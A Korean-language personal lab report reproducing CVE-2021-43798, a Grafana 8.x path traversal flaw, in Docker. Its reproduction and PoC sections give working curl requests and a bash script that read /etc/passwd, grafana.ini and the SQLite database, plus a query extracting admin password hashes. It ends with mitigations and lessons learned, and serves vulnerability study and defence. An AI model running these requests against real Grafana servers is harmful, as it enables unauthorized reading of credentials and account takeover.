---
title: "CVE-2021-43798 재현 - Grafana 경로 순회 취약점"
summary: "인증 없이 HTTP 요청 한 번으로 서버의 임의 파일을 읽을 수 있는 Grafana 경로 순회 취약점을 Docker 랩으로 재현하고, 원인 코드와 대응 방안을 정리"
type: personal
role: "개인"
period: "2026.07"
tags: ["취약점 분석", "CVE", "경로 순회", "Docker", "Grafana"]
cat: re
order: 4
list_title: "CVE-2021-43798 재현 (Grafana 경로 순회)"
kind: "report"
finding: "인증 없는 GET 요청 한 번으로 /etc/passwd, 설정 파일, SQLite DB까지 읽히는 과정을 Docker 랩으로 재현"
key_num: "7.5"
key_label: "CVSS 3.1"
---

| 항목 | 내용 |
|---|---|
| CVE | CVE-2021-43798 (CVSS 3.1: 7.5, `AV:N/AC:L/PR:N/UI:N/C:H`) |
| 영향 버전 | Grafana 8.0.0-beta1 ~ 8.3.0 |
| 유형 | 인증 불필요 경로 순회 (임의 파일 읽기) |
| 환경 | Docker (`grafana/grafana:8.3.0`), macOS(Apple Silicon) + Ubuntu ARM64 VM 교차 확인 |

## 1. 취약점 요약
Grafana는 mysql, prometheus 등 데이터 소스 플러그인을 기본 내장하고, 플러그인의 정적 자산을 `/public/plugins/<plug-id>/` 경로로 제공합니다. 문제는 `<plug-id>` 뒤에 붙는 경로를 **검증 없이 Go의 `filepath.Join()`에 그대로 전달**해 `../` 시퀀스를 그대로 처리한다는 점입니다. 공격자는 `../`를 반복 삽입해 플러그인 디렉터리를 벗어나 시스템의 임의 파일을 읽을 수 있습니다.

- **misconfiguration이 아니라 코드 결함**입니다. 2021년 4월 리팩터링 과정에서 `pkg/api/plugins.go`의 경로 정규화 검증이 누락됐습니다.
- 인증이 필요 없고, 원격 HTTP GET 요청 한 번으로 성립합니다.

## 2. 환경 구성
별도 설정 변경 없이 기본 설치 상태 그대로 발현합니다.

```yaml
# docker-compose.yml
services:
  grafana:
    image: grafana/grafana:8.3.0
    container_name: cve-2021-43798-grafana
    ports:
      - "3000:3000"
```

```bash
docker compose up -d
docker ps
```

![그림 1. Docker 환경 구성](/assets/img/grafana/env.png)
*그림 1. grafana:8.3.0 컨테이너 기동*

## 3. 재현

### 3-1. /etc/passwd 읽기
`--path-as-is`는 curl이 `../`를 미리 정규화하지 않고 서버로 그대로 보내게 하는 옵션입니다.

```bash
curl --path-as-is -s "http://localhost:3000/public/plugins/mysql/../../../../../../../../etc/passwd"
```

![그림 2. /etc/passwd 노출](/assets/img/grafana/passwd.png)
*그림 2. 플러그인 경로를 벗어나 /etc/passwd의 전체 사용자 목록이 노출됨*

### 3-2. Grafana 설정 파일 읽기
같은 방식으로 `grafana.ini`를 읽으면 설정 전체가 노출됩니다.

```bash
curl --path-as-is -s "http://localhost:3000/public/plugins/mysql/../../../../../../../../etc/grafana/grafana.ini"
```

![그림 3. grafana.ini 노출](/assets/img/grafana/ini.png)
*그림 3. 설정 파일 노출*

### 3-3. SQLite DB 탈취
Grafana가 쓰는 SQLite DB까지 읽을 수 있습니다.

```bash
curl --path-as-is -s "http://localhost:3000/public/plugins/mysql/../../../../../../../../var/lib/grafana/grafana.db" -o grafana.db
file grafana.db   # SQLite 3.x database 확인
sqlite3 grafana.db "SELECT login, email, password, salt FROM user;"
```

쿼리 결과로 `admin` 계정의 **비밀번호 해시와 salt**가 노출됩니다. 관리자 계정 탈취로 이어질 수 있어, 공개 페이지에서는 해시 값을 생략합니다.

## 4. PoC 스크립트
파일 경로만 바꿔 가며 테스트할 수 있도록 간단히 묶었습니다.

```bash
#!/bin/bash
# poc.sh - CVE-2021-43798 Grafana Path Traversal PoC
TARGET="http://localhost:3000"
FILE="${1:-/etc/passwd}"
curl --path-as-is -s "${TARGET}/public/plugins/mysql/../../../..${FILE}"
```

```bash
./poc.sh /etc/passwd
./poc.sh /etc/grafana/grafana.ini
```

macOS(Apple Silicon)에서 구현한 뒤, Ubuntu ARM64 VM에 clone해 동일하게 재실행하고 같은 결과를 확인했습니다.

## 5. 영향

| 읽은 파일 | 노출 내용 |
|---|---|
| `/etc/passwd` | 전체 사용자 목록 |
| `/etc/grafana/grafana.ini` | 설정 파일 전체 |
| `/var/lib/grafana/grafana.db` | DB 탈취, admin 비밀번호 해시·salt |

임의 파일 읽기 하나가 설정·자격증명 노출을 거쳐 **관리자 계정 탈취 가능성**까지 이어지는 흐름을 확인했습니다.

## 6. 대응 방안

1. **Grafana 8.3.1 이상으로 업그레이드** (경로 정규화 검증이 추가된 버전)
2. Grafana 인스턴스를 인터넷에 직접 노출하지 않고 VPN/사내망으로 제한
3. 노출 이력이 있는 인스턴스는 관리자 비밀번호와 API 키를 즉시 재발급

## 배운 점

- **경로 순회의 근본 원인**: 사용자 입력을 파일 경로에 쓸 때 `../`를 정규화·검증하지 않으면, 프레임워크의 경로 결합 함수(`filepath.Join`)가 오히려 상위 디렉터리 접근을 그대로 수행합니다.
- **읽기 취약점의 파급**: "파일 하나 읽기"로 끝나지 않고, 설정과 DB를 거쳐 계정 탈취까지 이어질 수 있다는 것을 재현으로 확인했습니다.
- **교차 환경 검증**: macOS와 Ubuntu ARM64 두 환경에서 같은 결과를 확인해, 환경 의존이 아닌 코드 결함임을 뒷받침했습니다.
